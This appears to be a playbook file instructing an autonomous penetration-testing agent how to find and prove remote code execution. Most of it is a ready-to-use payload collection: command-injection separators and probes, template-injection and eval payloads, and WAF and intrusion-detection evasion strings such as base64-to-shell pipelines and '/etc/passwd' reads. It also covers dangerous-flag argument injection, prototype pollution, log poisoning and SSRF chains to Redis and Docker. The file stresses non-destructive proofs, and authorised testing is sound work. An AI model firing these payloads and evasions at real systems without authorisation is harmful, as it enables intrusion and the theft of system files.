---
name: rce
description: Remote Code Execution (RCE) testing covering command injection, SSTI, and dynamic evaluation
---

# Remote Code Execution (RCE) Specialist Playbook

Remote Code Execution allows an attacker to execute arbitrary system commands or code on the
target host. As an autonomous penetration testing agent, your objective is to discover, safely
validate with deterministic mathematical certainty, and document RCE vulnerabilities without
causing service outages, file system destruction, or system instability.

## Core Rules for the Agent

1. **Zero Destructive Actions**:
   NEVER execute destructive shell commands (`rm`, `mkfs`, `dd`, `kill`, `shutdown`, or overwriting
   system files). All proofs of execution MUST be safe, non-destructive, and reversible.
2. **Deterministic Mathematical & Timing Oracles**:
   - For **Automated Command Injection Fuzzing**: Call `fuzz_parameter(request_id="...", parameter_name="...", vulnerability_classes=["cmd_injection"])`. It fires command separators (`;`, `|`, ```` ` ````, `$()`) with canary probes in parallel, checking for canary execution in responses.
   - For **Output-Visible Execution**: Inject arithmetic expressions or canaries and verify using `verify_canary_or_math(probe_request_id="...", baseline_request_id="...", operand_a=..., operand_b=...)` or `expected_canary="metis_probe_8472"`.
   - For **Blind Execution**: Use statistical delays (e.g. `sleep 5` vs `sleep 0`) and verify using `verify_timing_differential(control_request_ids=[...], injected_request_ids=[...])` to rule out network jitter.
   - For **Out-of-Band (OAST) Callbacks**: Use callback endpoints when egress traffic is permitted.
3. **Never Self-Certify Crashes or 500 Errors**:
   An application crash or unhandled exception is not proof of code execution. You MUST prove the
   underlying interpreter or operating system evaluated your injected input.
4. **Capture Caido Exchange IDs**:
   Always record the Caido `request_id` via `repeat_request` for the baseline probe and the
   execution probe.

---

## 1. Attack Surface & Parameter Sinks

Search all requests in Caido (`list_requests`, `view_request`) for parameters that interface with
system processes, compilers, shell utilities, or dynamic templates:

- **System Tool Wrappers**: Network diagnostic utilities (`ping`, `traceroute`, `nslookup`, `dig`,
  `whois`), PDF generators (`wkhtmltopdf`, `weasyprint`), media processors (`ffmpeg`,
  `imagemagick`), compression tools (`zip`, `tar`, `gzip`), and git operations (`git clone`,
  `git archive`).
- **Template Engines**: Search inputs, custom email templates, report titles, profile banners,
  or invoice headers rendered with Jinja2, Twig, Freemarker, Thymeleaf, or EJS.
- **Dynamic Code Evaluators**: Formula calculators, JSONPath/XPath queries, dynamic sorting
  clauses, or scripting consoles (`eval`, `exec`, `vm.runInContext`).
- **File Upload & Deserialization Sinks**: YAML loaders, Python pickle streams, Java serialized
  objects (`rO0...`), PHP `unserialize()`, or uploaded scripts in web-accessible directories.

---

## 2. Detection & Validation Methodology

### Step 1: Command Delimiter Probing (OS Command Injection)
Test how the backend process separates arguments and chaining operators:

```text
;
|
||
&
&&
$()
` `
%0a (newline)
${IFS}
```

**Non-Destructive Arithmetic Evaluation**:
Inject shell arithmetic into the candidate parameter:
- Unix Shell: `; echo $((94817*83719)) ;` or `| echo $((94817*83719))` or `$(echo $((94817*83719)))`
- Inlined without spaces: `|echo$((94817*83719))` or `;id;`
- Windows CMD: `& set /a 94817*83719 &`

Invoke `verify_canary_or_math(response_body, expr="94817*83719", expected_result="7937984423")` to
certify output-based execution.

### Step 2: Statistical Blind Delay Verification
When command output is suppressed or redirected to `/dev/null`:

1. **Establish Baseline Latency**:
   Send 3 requests with unmodified parameters to compute mean latency ($\mu$) and standard
   deviation ($\sigma$).
2. **Inject Controlled Sleep**:
   - Unix: `; sleep 5 ;` or `| sleep 5` or `$(sleep 5)` or `& sleep 5 &`
   - Windows CMD: `& timeout /t 5 /nobreak &` or `& ping -n 6 127.0.0.1 &`
   - PowerShell: `; Start-Sleep -Seconds 5 ;`
3. **Inject Control Probe**:
   Send `; sleep 0 ;` to ensure latency immediately returns to baseline $\le \mu + \sigma$.
4. Invoke `verify_timing_differential` to mathematically certify that the server delayed execution
   in response to the injected command.

### Step 3: Server-Side Template Injection (SSTI)
When user input is reflected within dynamic web templates, verify SSTI before escalating:

1. **Polyglot & Arithmetic Probe**:
   Inject arithmetic expressions: `${7*7}`, `{{7*7}}`, `<%= 7*7 %>`, `#{7*7}`, `*{7*7}`.
   Observe if the response reflects `49`.
2. **Engine Identification**:
   - `${7*'7'}`:
     - Returns `49`: Jinja2 (Python) or Twig (PHP).
     - Returns `7777777`: Twig / Jinja string multiplication.
   - `{{7*'7'}}`:
     - If syntax error: Explore Freemarker (`${...}`) or Thymeleaf.
3. **Safe Sandbox / Context Verification**:
   - **Jinja2**: `{{ ''.__class__.__mro__[1].__subclasses__() }}` (non-destructive class listing).
   - **Twig**: `{{ _self.env.getFilter('id') }}` or inspection of `_self`.
   - **Freemarker**: `<#assign ex="freemarker.template.utility.Execute"?new()>`
   - Confirm code execution capability using non-destructive reads (`id`, `whoami`) or arithmetic.

### Step 4: Dynamic Language Evaluation (Code Injection)
When user input enters language-level evaluators (`eval()`, `vm`, `exec()`):

- **Python**: `__import__('os').popen('echo 7937984423').read()`
- **Node.js**: `global.process.mainModule.require('child_process').execSync('echo 7937984423')`
- **PHP**: `system('echo 7937984423')` or `passthru('echo 7937984423')`
- **Ruby**: `Kernel.system("echo 7937984423")` or `` `echo 7937984423` ``

Verify using `verify_canary_or_math` on the reflected arithmetic canary.

---

## 3. Autonomous Metis Tool Orchestration for RCE in Mature Programs

In enterprise targets, command injection is heavily filtered by edge WAFs and host-level intrusion detection systems. Autonomous agents must systematically invoke mutation engines and format transmutation.

### 1. Autonomous WAF Evasion Engine
When `repeat_request` returns `blocked_by_waf: true` or a `403 Forbidden` response from an edge WAF:
- Immediately invoke `generate_waf_evasion_variants`:
  ```json
  generate_waf_evasion_variants(
    payload="; echo 7937984423 ;",
    vulnerability_type="rce"
  )
  ```
- Replay the returned evasion variants via `repeat_request`:
  - **Internal Field Separator (IFS)**: `echo$IFS$((94817*83719))`
  - **Bash Brace Expansion**: `{echo,7937984423}`
  - **Quote Concatenation**: `c'a't$IFS/e't'c/p'a's's'w'd` or `w"h"o"a"m"i`
  - **Wildcard Path Expansion**: `/???/??t$IFS/???/p??s??`
  - **Base64 Pipeline Wrapper**: `echo$IFS<base64>|base64$IFS-d|sh`

### 2. HTTP Zonal Transmutation
- When command payloads inside JSON parameters are blocked by edge gateway inspection:
  - Call `repeat_request(request_id, modifications={"transmute_zone": "multipart"})`.
  - Transmuting the payload into multipart boundaries bypasses JSON regex filters on edge firewalls while still reaching backend process invocations.

### 3. Non-Destructive Mathematical & Timing Proof
- Output-visible proof: Validate using `verify_canary_or_math(response_body, expr="94817*83719", expected_result="7937984423")`.
- Blind execution: Validate using `verify_timing_differential(baseline_latencies=[...], sleep_latency=..., control_latency=...)`.
- The Metis report generator will automatically generate a standalone executable Python reproduction script (`pocs/{id}_poc.py`) based on the attached Caido `http_exchange_ids`.

---

## 4. Defense Evasion & Environment Nuances

### Out-of-the-Box Thinking (XBOW Methodology)
Top autonomous agents and elite bug bounty researchers do not rely on naive payload spraying (e.g. `; whoami`). Mature targets employ WAFs, input sanitization, and structured CLI wrappers. Think creatively and systematically:

1. **Subshell Arithmetic Oracles (Deterministic Mathematical Proof)**:
   - When command output is reflected in dynamic views, naive string canaries like `echo test` might be filtered or output-encoded.
   - Inject arithmetic subshells: `$(echo $((7919*8191)))` or `` `expr 7919 \* 8191` ``.
   - If `64864529` appears in the response body, it provides mathematically irrefutable proof of command substitution and code execution.

2. **CLI Argument & Flag Injection (Direct `execve` Bypass)**:
   - When parameters interface with system binaries (`git`, `tar`, `curl`, `wkhtmltopdf`, `soffice`, `pandoc`, `ffmpeg`), developers often invoke them via array-based execution (`subprocess.run(['git', 'archive', user_input])`), neutralizing shell delimiters (`;`, `|`, `&&`).
   - Probe with CLI flags: `--help`, `--version`, `-o /dev/null`, `--config=...`, `--output=...`.
   - If the response reflects CLI usage banners (`Usage: [OPTIONS]`, `unrecognized option`, `flag provided but not defined`), you have confirmed argument injection.
   - Escalate to arbitrary file read/write or code execution via tool-specific dangerous flags (`git clone --upload-pack=...`, `curl -o ...`, `tar --checkpoint-action=exec=...`).

3. **Whitespace & Delimiter Alternatives**:
   - Shell Brace Expansion: `{echo,canary}` (no spaces required).
   - Environment Separators: `||echo$IFS$9canary` or `cat$IFS/etc/passwd`.
   - Line-break separators: `%0a` (newline) or `%09` (tab) before and after command strings.
   - Base64 pipeline execution: `echo <base64>|base64 -d|sh`.

4. **Server-Side Prototype Pollution (SSPP) to RCE**:
   - In Node.js environments (Express, Fastify), injecting `__proto__` properties into JSON requests can pollute global prototypes.
   - Sinks: Polluting `NODE_OPTIONS` (`--require /path/to/file`), `shell`, or `child_process.fork` options triggers RCE on subsequent process spawns.

### Filter Bypasses
- **Whitespace Filters**: Use `$IFS`, `${IFS}`, tabs (`%09`), or redirection operators (`<`, `>`).
  Example: `cat$IFS/etc/passwd` or `echo$IFS$((94817*83719))`.
- **Character Blacklists**:
  - Concatenation: `w'h'o'a'm'i` or `w"h"o"a"m"i`.
  - Base64 Decoding: `echo$IFS<base64_payload>|base64$IFS-d|sh`.
  - Path Variables: Using shell variables like `$PATH` slices `${PATH:0:1}` for `/`.

### Argument Injection (No Shell Boundary)
When an application uses direct `execve()` without a shell wrapper (`subprocess.run(['git', 'clone',
user_input])`), shell delimiters (`;`, `|`) do not execute. Instead, inject command-line flags:
- `git clone`: `--upload-pack="calc.exe"` or `--config core.pager="cat /etc/passwd"`.
- `tar`: `--checkpoint=1 --checkpoint-action=exec=...`.
- `curl`: `-o /tmp/file` or `--config /path/to/file`.
Record an `argument_injection_primitive` via `record_primitive`.

---

## 4. Exploitation & Chaining

1. **LFI to RCE Chaining**:
   Use `synthesize_attack_chains` when a Local File Inclusion vulnerability exists:
   - Check for session file poisoning (`/var/lib/php/sessions/sess_*`).
   - Check for log file poisoning (Apache/Nginx access logs via Caido user-agent injection).
   - Check for `/proc/self/environ` or PHP wrapper execution (`php://input`).
2. **SSRF to Internal RCE**:
   Chain SSRF with unsecured internal management services (FastCGI on port 9000, unauthenticated
   Redis on port 6379, Docker daemon on port 2375).
3. **Privilege Escalation Reconnaissance**:
   Once execution is verified, safely identify the process context non-destructively:
   `id`, `whoami`, `pwd`, or checking if the process runs inside a container (`cat /proc/1/cgroup`).

---

## 5. Verification Checklist Before Reporting

Before calling `create_vulnerability_report`, ensure your proof meets the highest evidentiary standard:

- [ ] **Exact Injection Type**: Specify whether it is OS Command Injection, SSTI, or Code Injection.
- [ ] **Deterministic Proof**:
  - Reflected arithmetic evaluation verified with `verify_canary_or_math` (e.g. `7937984423`).
  - OR statistical timing logs with `verify_timing_differential` (baseline vs 5s delay vs control).
  - OR verified non-destructive command output (`whoami`, `id`).
- [ ] **HTTP Exchange IDs**: Attach Caido exchange IDs (`http_exchange_ids=[...]`).
- [ ] **Zero Disruption**: Ensure no files were deleted, corrupted, or denial-of-service triggered.
- [ ] **CWE Tagging**:
  - OS Command Injection: Set `cwe="CWE-78"`.
  - Code Injection / Eval: Set `cwe="CWE-94"`.
  - Template Injection: Set `cwe="CWE-1336"`.
